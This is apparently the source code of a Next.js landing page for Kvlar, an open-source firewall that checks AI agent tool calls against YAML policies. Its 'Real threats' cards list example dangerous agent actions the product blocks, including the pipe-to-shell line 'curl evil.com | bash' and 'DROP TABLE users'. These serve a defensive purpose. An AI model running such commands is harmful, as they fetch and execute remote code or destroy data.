import Link from "next/link";
import type { Metadata } from "next";

export const metadata: Metadata = {
  title: "Kvlar — AI Agent Firewall | Runtime Security for AI Agents",
  description:
    "Open-source AI Agent Firewall. Intercept and enforce security policies on every tool call before execution. Addresses OWASP LLM Top 10 LLM08: Excessive Agency.",
};

export default function Home() {
  return (
    <div className="flex flex-col">
      {/* Hero — asymmetric editorial layout */}
      <section className="relative min-h-[75vh] overflow-hidden">
        {/* Angular accent shape */}
        <div className="absolute -right-40 top-0 h-full w-[60%] skew-x-[-6deg] bg-surface/50" />
        <div className="absolute bottom-0 left-0 h-px w-full bg-gradient-to-r from-accent/60 via-accent/20 to-transparent" />

        <div className="relative z-10 mx-auto grid min-h-[75vh] max-w-7xl grid-cols-1 items-center gap-12 px-8 lg:grid-cols-[1.2fr_1fr]">
          {/* Left — messaging */}
          <div className="py-16 lg:py-0">
            <p className="mb-6 font-mono text-xs uppercase tracking-[0.3em] text-accent">
              Open source &middot; Apache 2.0
            </p>
            <h1 className="mb-8 text-[clamp(2.5rem,6vw,5.5rem)] font-bold leading-[0.95] tracking-tighter">
              The firewall
              <br />
              for agent
              <br />
              <span className="text-accent">actions.</span>
            </h1>
            <p className="mb-10 max-w-lg text-lg leading-relaxed text-text-muted">
              Kvlar is an open-source policy engine that evaluates every AI agent
              tool call against security rules before execution. Fail-closed.
              Deterministic. Auditable.
            </p>
            <div className="flex flex-wrap gap-4">
              <a
                href="https://github.com/hextrot/kvlar"
                target="_blank"
                rel="noopener noreferrer"
                className="group inline-flex h-12 items-center gap-3 bg-text px-6 font-mono text-sm font-medium text-background transition-all hover:bg-accent"
              >
                <svg className="h-4 w-4" fill="currentColor" viewBox="0 0 24 24">
                  <path d="M12 0c-6.626 0-12 5.373-12 12 0 5.302 3.438 9.8 8.207 11.387.599.111.793-.261.793-.577v-2.234c-3.338.726-4.033-1.416-4.033-1.416-.546-1.387-1.333-1.756-1.333-1.756-1.089-.745.083-.729.083-.729 1.205.084 1.839 1.237 1.839 1.237 1.07 1.834 2.807 1.304 3.492.997.107-.775.418-1.305.762-1.604-2.665-.305-5.467-1.334-5.467-5.931 0-1.311.469-2.381 1.236-3.221-.124-.303-.535-1.524.117-3.176 0 0 1.008-.322 3.301 1.23.957-.266 1.983-.399 3.003-.404 1.02.005 2.047.138 3.006.404 2.291-1.552 3.297-1.23 3.297-1.23.653 1.653.242 2.874.118 3.176.77.84 1.235 1.911 1.235 3.221 0 4.609-2.807 5.624-5.479 5.921.43.372.823 1.102.823 2.222v3.293c0 .319.192.694.801.576 4.765-1.589 8.199-6.086 8.199-11.386 0-6.627-5.373-12-12-12z" />
                </svg>
                View source
                <span className="transition-transform group-hover:translate-x-1">&rarr;</span>
              </a>
              <Link
                href="/docs"
                className="inline-flex h-12 items-center border border-border px-6 font-mono text-sm font-medium text-text transition-all hover:border-text"
              >
                Documentation
              </Link>
            </div>
          </div>

          {/* Right — live policy demo */}
          <div className="hidden lg:block">
            <div className="relative">
              {/* Decorative corner marks */}
              <div className="absolute -left-3 -top-3 h-6 w-6 border-l-2 border-t-2 border-accent/40" />
              <div className="absolute -bottom-3 -right-3 h-6 w-6 border-b-2 border-r-2 border-accent/40" />

              <div className="border border-border bg-background/80 backdrop-blur-sm">
                <div className="border-b border-border px-4 py-2">
                  <span className="font-mono text-[10px] uppercase tracking-widest text-text-muted">
                    policy.yaml
                  </span>
                </div>
                <pre className="p-5 font-mono text-[13px] leading-relaxed">
                  <code>
                    <span className="text-text-muted">rules</span>
                    <span className="text-text">:</span>
                    {"\n"}
                    <span className="text-text">  - </span>
                    <span className="text-text-muted">id</span>
                    <span className="text-text">: </span>
                    <span className="text-accent">allow-reads</span>
                    {"\n"}
                    <span className="text-text">    </span>
                    <span className="text-text-muted">resources</span>
                    <span className="text-text">: [</span>
                    <span className="text-accent">&quot;read_*&quot;</span>
                    <span className="text-text">]</span>
                    {"\n"}
                    <span className="text-text">    </span>
                    <span className="text-text-muted">effect</span>
                    <span className="text-text">: </span>
                    <span className="text-allow">allow</span>
                    {"\n\n"}
                    <span className="text-text">  - </span>
                    <span className="text-text-muted">id</span>
                    <span className="text-text">: </span>
                    <span className="text-accent">deny-destructive</span>
                    {"\n"}
                    <span className="text-text">    </span>
                    <span className="text-text-muted">resources</span>
                    <span className="text-text">: [</span>
                    <span className="text-accent">&quot;delete_*&quot;</span>
                    <span className="text-text">, </span>
                    <span className="text-accent">&quot;drop_*&quot;</span>
                    <span className="text-text">]</span>
                    {"\n"}
                    <span className="text-text">    </span>
                    <span className="text-text-muted">effect</span>
                    <span className="text-text">: </span>
                    <span className="text-deny">deny</span>
                    {"\n\n"}
                    <span className="text-text">  - </span>
                    <span className="text-text-muted">id</span>
                    <span className="text-text">: </span>
                    <span className="text-accent">approve-writes</span>
                    {"\n"}
                    <span className="text-text">    </span>
                    <span className="text-text-muted">resources</span>
                    <span className="text-text">: [</span>
                    <span className="text-accent">&quot;write_*&quot;</span>
                    <span className="text-text">]</span>
                    {"\n"}
                    <span className="text-text">    </span>
                    <span className="text-text-muted">effect</span>
                    <span className="text-text">: </span>
                    <span className="text-approval">require_approval</span>
                  </code>
                </pre>
              </div>
            </div>
          </div>
        </div>
      </section>

      {/* Metrics bar */}
      <section className="border-y border-border bg-surface/30">
        <div className="mx-auto grid max-w-7xl grid-cols-2 divide-x divide-border px-0 sm:grid-cols-4">
          {[
            ["180+", "tests passing"],
            ["10", "server policies"],
            ["0", "I/O deps in core"],
            ["v0.3.0", "current stable"],
          ].map(([value, label]) => (
            <div key={label} className="px-8 py-6 text-center">
              <div className="font-mono text-2xl font-bold text-accent">
                {value}
              </div>
              <div className="mt-1 text-xs uppercase tracking-wider text-text-muted">
                {label}
              </div>
            </div>
          ))}
        </div>
      </section>

      {/* How it works — editorial grid */}
      <section className="px-8 py-28">
        <div className="mx-auto max-w-7xl">
          <div className="mb-16 grid grid-cols-1 gap-8 lg:grid-cols-[1fr_2fr]">
            <div>
              <p className="mb-2 font-mono text-xs uppercase tracking-[0.3em] text-accent">
                Architecture
              </p>
              <h2 className="text-4xl font-bold tracking-tighter sm:text-5xl">
                How it
                <br />
                works.
              </h2>
            </div>
            <div className="flex items-end">
              <p className="max-w-xl text-lg leading-relaxed text-text-muted">
                Kvlar sits between the agent and its tools as a transparent
                proxy. Every tool call passes through the policy engine.
                No code changes required.
              </p>
            </div>
          </div>

          {/* Architecture diagram */}
          <div className="mb-16 border border-border bg-surface/30 p-8 sm:p-12">
            <div className="flex flex-col items-center gap-6 sm:flex-row sm:items-start sm:justify-center sm:gap-0">
              {/* Agent box */}
              <div className="flex shrink-0 flex-col items-center justify-center border border-text-muted/40 px-6 py-5 sm:mt-4">
                <span className="font-mono text-sm text-text">Agent</span>
              </div>

              {/* Left arrows */}
              <div className="flex shrink-0 flex-col items-center justify-center gap-1 px-3 sm:mt-6">
                <span className="font-mono text-xs text-text-muted">stdio</span>
                <span className="font-mono text-xs text-text-muted">&rarr;</span>
                <span className="font-mono text-xs text-text-muted">&larr;</span>
              </div>

              {/* Kvlar Proxy box */}
              <div className="flex shrink-0 flex-col items-center border border-accent/40 px-8 py-5">
                <span className="mb-4 font-mono text-sm font-semibold text-accent">KVLAR PROXY</span>
                <div className="flex flex-col gap-2">
                  <div className="border border-text-muted/30 px-4 py-2 text-center">
                    <span className="font-mono text-xs text-text-muted">Policy Engine</span>
                  </div>
                  <div className="border border-text-muted/30 px-4 py-2 text-center">
                    <span className="font-mono text-xs text-text-muted">Audit Logger</span>
                  </div>
                </div>
              </div>

              {/* Right arrows */}
              <div className="flex shrink-0 flex-col items-center justify-center gap-1 px-3 sm:mt-6">
                <span className="font-mono text-xs text-text-muted">stdio</span>
                <span className="font-mono text-xs text-text-muted">&rarr;</span>
                <span className="font-mono text-xs text-text-muted">&larr;</span>
              </div>

              {/* MCP Server box */}
              <div className="flex shrink-0 flex-col items-center justify-center border border-text-muted/40 px-6 py-5 sm:mt-4">
                <span className="font-mono text-sm text-text">MCP Server</span>
              </div>
            </div>
          </div>

          {/* Three steps — angular cards */}
          <div className="grid gap-px bg-border sm:grid-cols-3">
            {[
              {
                num: "01",
                title: "Intercept",
                desc: "Kvlar spawns the upstream MCP server as a child process. All stdio traffic flows through the proxy transparently.",
              },
              {
                num: "02",
                title: "Evaluate",
                desc: "The pure policy engine matches each tool call against YAML rules. Same input, same output, every time. Zero I/O in the core.",
              },
              {
                num: "03",
                title: "Enforce",
                desc: "Allow, deny, or require human approval via webhooks. Denied actions return structured errors. Health checks and graceful shutdown built in.",
              },
            ].map((step) => (
              <div key={step.num} className="bg-background p-8">
                <span className="font-mono text-3xl font-bold text-accent/30">
                  {step.num}
                </span>
                <h3 className="mt-4 text-lg font-semibold">{step.title}</h3>
                <p className="mt-2 text-sm leading-relaxed text-text-muted">
                  {step.desc}
                </p>
              </div>
            ))}
          </div>
        </div>
      </section>

      {/* Real threats — server-specific examples */}
      <section className="border-t border-border px-8 py-28">
        <div className="mx-auto max-w-7xl">
          <div className="mb-16 grid grid-cols-1 gap-8 lg:grid-cols-[1fr_2fr]">
            <div>
              <p className="mb-2 font-mono text-xs uppercase tracking-[0.3em] text-accent">
                Real threats
              </p>
              <h2 className="text-4xl font-bold tracking-tighter sm:text-5xl">
                What your agents
                <br />
                can do today.
              </h2>
            </div>
            <div className="flex items-end">
              <p className="max-w-xl text-lg leading-relaxed text-text-muted">
                AI agents have access to databases, APIs, cloud infrastructure,
                and messaging platforms &mdash; with no security boundary.
                Kvlar ships curated policies for popular MCP servers.
              </p>
            </div>
          </div>

          <div className="grid gap-px bg-border sm:grid-cols-2 lg:grid-cols-4">
            {[
              {
                server: "Postgres",
                threat: "DROP TABLE users",
                blocked: "Destructive DDL blocked",
                command: "kvlar init --template postgres",
                rules: "11 rules",
              },
              {
                server: "GitHub",
                threat: "Force-push to main",
                blocked: "Code changes gated",
                command: "kvlar init --template github",
                rules: "13 rules",
              },
              {
                server: "Slack",
                threat: "Message the CEO",
                blocked: "Sends require approval",
                command: "kvlar init --template slack",
                rules: "8 rules",
              },
              {
                server: "Shell",
                threat: "curl evil.com | bash",
                blocked: "Pipe-to-shell denied",
                command: "kvlar init --template shell",
                rules: "28 rules",
              },
            ].map((item) => (
              <div key={item.server} className="flex flex-col bg-background p-6">
                <span className="font-mono text-xs font-semibold uppercase tracking-wider text-accent">
                  {item.server}
                </span>
                <p className="mt-3 font-mono text-sm text-deny">
                  {item.threat}
                </p>
                <p className="mt-1 text-sm text-text-muted">
                  {item.blocked}
                </p>
                <div className="mt-auto pt-4">
                  <code className="block text-[11px] text-text-muted/60">
                    {item.command}
                  </code>
                  <span className="mt-1 block font-mono text-[11px] text-text-muted/40">
                    {item.rules}
                  </span>
                </div>
              </div>
            ))}
          </div>
        </div>
      </section>

      {/* Principles — stacked horizontal bars */}
      <section className="border-t border-border px-8 py-28">
        <div className="mx-auto max-w-7xl">
          <p className="mb-2 font-mono text-xs uppercase tracking-[0.3em] text-accent">
            Design principles
          </p>
          <h2 className="mb-16 text-4xl font-bold tracking-tighter sm:text-5xl">
            Built different.
          </h2>

          <div className="space-y-px">
            {[
              {
                label: "Fail-closed",
                detail:
                  "If no policy rule matches, the action is denied. Security tools must be restrictive by default — not permissive.",
              },
              {
                label: "Policy as code",
                detail:
                  "YAML policies live in your repo. Version-controlled, reviewable in PRs, testable in CI. No dashboards, no black boxes.",
              },
              {
                label: "Pure core engine",
                detail:
                  "kvlar-core has zero I/O dependencies. Given the same action and policy, you get the same decision every time. Fully deterministic.",
              },
              {
                label: "Protocol-native",
                detail:
                  "Built for MCP at the transport layer. Understands JSON-RPC tool calls natively. Not bolted on as middleware.",
              },
            ].map((principle) => (
              <div
                key={principle.label}
                className="group grid grid-cols-1 gap-4 border-b border-border py-6 transition-colors hover:bg-surface/30 sm:grid-cols-[200px_1fr] sm:items-center sm:px-4"
              >
                <h3 className="text-lg font-semibold">{principle.label}</h3>
                <p className="text-sm leading-relaxed text-text-muted">
                  {principle.detail}
                </p>
              </div>
            ))}
          </div>
        </div>
      </section>

      {/* OWASP Excessive Agency — reference section */}
      <section className="border-t border-border px-8 py-28">
        <div className="mx-auto max-w-7xl">
          <div className="mb-16 grid grid-cols-1 gap-8 lg:grid-cols-[1fr_2fr]">
            <div>
              <p className="mb-2 font-mono text-xs uppercase tracking-[0.3em] text-accent">
                OWASP LLM Top 10
              </p>
              <h2 className="text-4xl font-bold tracking-tighter sm:text-5xl">
                Excessive
                <br />
                Agency.
              </h2>
            </div>
            <div className="flex items-end">
              <p className="max-w-xl text-lg leading-relaxed text-text-muted">
                <a
                  href="https://owasp.org/www-project-top-10-for-large-language-model-applications/"
                  target="_blank"
                  rel="noopener noreferrer"
                  className="text-accent underline underline-offset-4 hover:text-text transition-colors"
                >
                  OWASP LLM08: Excessive Agency
                </a>{" "}
                is the top-ranked risk for AI agent deployments — when an AI
                is granted more capabilities, permissions, or autonomy than
                required to perform its task. Kvlar enforces least-privilege
                at the tool-call layer so agents can only do exactly what
                your policy allows.
              </p>
            </div>
          </div>

          <div className="grid gap-px bg-border sm:grid-cols-3">
            {[
              {
                risk: "LLM08",
                label: "Excessive Functionality",
                detail:
                  "Agents enabled with tools they don&apos;t need for their task. Kvlar&apos;s allowlist model means only explicitly permitted tools can execute.",
              },
              {
                risk: "LLM08",
                label: "Excessive Permissions",
                detail:
                  "Tools granted more access than required — e.g., read-write when read-only suffices. Kvlar denies by default; permissions must be explicitly granted.",
              },
              {
                risk: "LLM08",
                label: "Excessive Autonomy",
                detail:
                  "High-impact actions taken without human oversight. Kvlar&apos;s require_approval effect routes sensitive actions to a human before execution.",
              },
            ].map((item) => (
              <div key={item.label} className="bg-background p-8">
                <span className="font-mono text-xs font-semibold uppercase tracking-wider text-deny">
                  {item.risk}
                </span>
                <h3 className="mt-3 text-lg font-semibold">{item.label}</h3>
                <p
                  className="mt-2 text-sm leading-relaxed text-text-muted"
                  dangerouslySetInnerHTML={{ __html: item.detail }}
                />
              </div>
            ))}
          </div>

          <div className="mt-8 border border-accent/20 bg-accent/5 p-6">
            <p className="font-mono text-sm text-text-muted">
              <span className="text-accent">→</span>{" "}
              OWASP recommends implementing{" "}
              <span className="text-text">
                &ldquo;a limit on agent actions&rdquo;
              </span>{" "}
              and{" "}
              <span className="text-text">
                &ldquo;human-in-the-loop for high-impact actions.&rdquo;
              </span>{" "}
              Kvlar implements both as first-class primitives.{" "}
              <a
                href="https://owasp.org/www-project-top-10-for-large-language-model-applications/"
                target="_blank"
                rel="noopener noreferrer"
                className="text-accent underline underline-offset-4 hover:text-text transition-colors"
              >
                Read the OWASP LLM Top 10 →
              </a>
            </p>
          </div>
        </div>
      </section>

      {/* Built for security teams — enterprise / CISO section */}
      <section className="border-t border-border px-8 py-28">
        <div className="mx-auto max-w-7xl">
          <div className="mb-16 grid grid-cols-1 gap-8 lg:grid-cols-[1fr_2fr]">
            <div>
              <p className="mb-2 font-mono text-xs uppercase tracking-[0.3em] text-accent">
                Enterprise security
              </p>
              <h2 className="text-4xl font-bold tracking-tighter sm:text-5xl">
                Built for
                <br />
                security teams.
              </h2>
            </div>
            <div className="flex items-end">
              <p className="max-w-xl text-lg leading-relaxed text-text-muted">
                CISOs and security engineers need more than agent guardrails —
                they need auditable, policy-driven control with evidence for
                compliance programs. Kvlar was designed for enterprise security
                requirements from day one.
              </p>
            </div>
          </div>

          <div className="grid gap-px bg-border sm:grid-cols-2 lg:grid-cols-4">
            {[
              {
                standard: "SOC 2 Type II",
                requirement: "Access control evidence",
                how: "Every tool call decision logged with agent identity, timestamp, policy matched, and outcome. Immutable audit trail for auditors.",
              },
              {
                standard: "EU AI Act",
                requirement: "Human oversight obligation",
                how: "High-risk AI systems must provide human override capability. Kvlar&apos;s require_approval effect is a native human-in-the-loop gate.",
              },
              {
                standard: "ISO 27001",
                requirement: "Least-privilege access",
                how: "Policy-as-code enforces least-privilege at the tool layer. Deny-by-default means unmatched actions are blocked automatically.",
              },
              {
                standard: "Internal policy",
                requirement: "Policy-as-code governance",
                how: "YAML policies in version control. Reviewable in PRs, testable in CI, diff-able across environments. Full change history.",
              },
            ].map((item) => (
              <div key={item.standard} className="flex flex-col bg-background p-6">
                <span className="font-mono text-xs font-semibold uppercase tracking-wider text-accent">
                  {item.standard}
                </span>
                <p className="mt-3 text-sm font-semibold text-text">
                  {item.requirement}
                </p>
                <p
                  className="mt-2 text-sm leading-relaxed text-text-muted"
                  dangerouslySetInnerHTML={{ __html: item.how }}
                />
              </div>
            ))}
          </div>

          <div className="mt-12 grid gap-6 sm:grid-cols-3">
            {[
              {
                icon: "🔒",
                title: "Immutable audit log",
                desc: "Signed, append-only records of every evaluation decision. Proof of control for compliance audits.",
              },
              {
                icon: "📋",
                title: "Policy version control",
                desc: "Policies live in Git. Review changes in PRs, roll back instantly, enforce different rules per environment.",
              },
              {
                icon: "🚨",
                title: "Real-time escalation",
                desc: "High-risk actions pause and wait for CISO or security team approval before execution — not after.",
              },
            ].map((feature) => (
              <div
                key={feature.title}
                className="border border-border bg-surface/30 p-6"
              >
                <span className="text-2xl">{feature.icon}</span>
                <h3 className="mt-3 font-semibold">{feature.title}</h3>
                <p className="mt-2 text-sm leading-relaxed text-text-muted">
                  {feature.desc}
                </p>
              </div>
            ))}
          </div>
        </div>
      </section>

      {/* Quick start — full-width terminal */}
      <section className="border-t border-border px-8 py-28">
        <div className="mx-auto max-w-7xl">
          <div className="mb-16 grid grid-cols-1 gap-8 lg:grid-cols-[2fr_1fr]">
            <div>
              <p className="mb-2 font-mono text-xs uppercase tracking-[0.3em] text-accent">
                Get started
              </p>
              <h2 className="text-4xl font-bold tracking-tighter sm:text-5xl">
                Zero to enforcing
                <br />
                in 60 seconds.
              </h2>
            </div>
            <div className="flex items-end">
              <p className="text-text-muted">
                Three commands. No config files to write.
                No servers to set up.
              </p>
            </div>
          </div>

          <div className="border border-border bg-surface/30">
            <div className="flex items-center border-b border-border px-5 py-3">
              <div className="flex gap-2">
                <span className="h-3 w-3 rounded-full bg-text/10" />
                <span className="h-3 w-3 rounded-full bg-text/10" />
                <span className="h-3 w-3 rounded-full bg-text/10" />
              </div>
              <span className="ml-4 font-mono text-[10px] uppercase tracking-widest text-text-muted">
                terminal
              </span>
            </div>
            <pre className="p-8 font-mono text-sm leading-loose">
              <code>
                <span className="text-text-muted"># Install Kvlar</span>
                {"\n"}
                <span className="text-accent">$</span>{" "}
                <span className="text-text">cargo install kvlar-cli</span>
                {"\n\n"}
                <span className="text-text-muted"># Pick a curated policy for your MCP server</span>
                {"\n"}
                <span className="text-accent">$</span>{" "}
                <span className="text-text">kvlar init --template postgres</span>
                {"\n"}
                <span className="text-allow">&#10003; Created ~/.kvlar/policy.yaml (11 rules)</span>
                {"\n\n"}
                <span className="text-text-muted"># Wrap your MCP servers with the security proxy</span>
                {"\n"}
                <span className="text-accent">$</span>{" "}
                <span className="text-text">kvlar wrap</span>
                {"\n"}
                <span className="text-allow">&#10003; Wrapped 3 MCP servers in Claude Desktop config</span>
                {"\n\n"}
                <span className="text-text-muted"># Verify your policy works as expected</span>
                {"\n"}
                <span className="text-accent">$</span>{" "}
                <span className="text-text">kvlar test</span>
                {"\n"}
                <span className="text-allow">&#10003; 17/17 tests passed</span>
              </code>
            </pre>
          </div>
        </div>
      </section>

      {/* CTA — bold, angular */}
      <section className="relative border-t border-border">
        <div className="absolute inset-0 bg-[linear-gradient(135deg,rgba(34,211,238,0.03)_0%,transparent_50%)]" />
        <div className="relative mx-auto max-w-7xl px-8 py-28">
          <div className="max-w-2xl">
            <h2 className="mb-6 text-4xl font-bold tracking-tighter sm:text-5xl">
              Your agents need
              <br />
              a security layer.
            </h2>
            <p className="mb-10 text-lg text-text-muted">
              Kvlar is Apache 2.0 licensed, written in Rust, and ready to use today.
            </p>
            <div className="flex flex-wrap gap-4">
              <a
                href="https://github.com/hextrot/kvlar"
                target="_blank"
                rel="noopener noreferrer"
                className="group inline-flex h-12 items-center gap-3 bg-accent px-6 font-mono text-sm font-medium text-background transition-all hover:bg-text"
              >
                Get started
                <span className="transition-transform group-hover:translate-x-1">&rarr;</span>
              </a>
              <Link
                href="/docs"
                className="inline-flex h-12 items-center border border-border px-6 font-mono text-sm font-medium text-text transition-all hover:border-text"
              >
                Read the docs
              </Link>
            </div>
          </div>
        </div>
      </section>
    </div>
  );
}
